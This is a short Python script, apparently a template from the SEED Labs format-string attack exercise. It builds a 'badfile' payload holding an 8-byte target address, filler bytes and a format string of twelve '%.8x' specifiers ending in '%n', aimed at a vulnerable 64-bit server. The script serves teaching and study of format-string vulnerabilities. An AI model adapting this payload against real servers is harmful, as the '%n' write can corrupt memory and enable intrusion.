#!/usr/bin/python3
import sys

# Initialize the content array
N = 1500
content = bytearray(0x0 for i in range(N))

# WebSeed: SEED's example stores a 4-byte integer (0xbfffeeee). The server is a
# 64-bit program, so an address is 8 bytes.
# This line shows how to store an 8-byte integer at offset 0
number  = 0x0000ffffffffeeee
content[0:8]  =  (number).to_bytes(8,byteorder='little')

# This line shows how to store an 8-byte string at offset 8
content[8:16]  =  ("abcdefgh").encode('latin-1')

# This line shows how to construct a string s with
#   12 of "%.8x", concatenated with a "%n"
s = "%.8x"*12 + "%n"

# The line shows how to store the string s at offset 16
fmt  = (s).encode('latin-1')
content[16:16+len(fmt)] = fmt

# Write the content to badfile
with open('badfile', 'wb') as f:
  f.write(content)
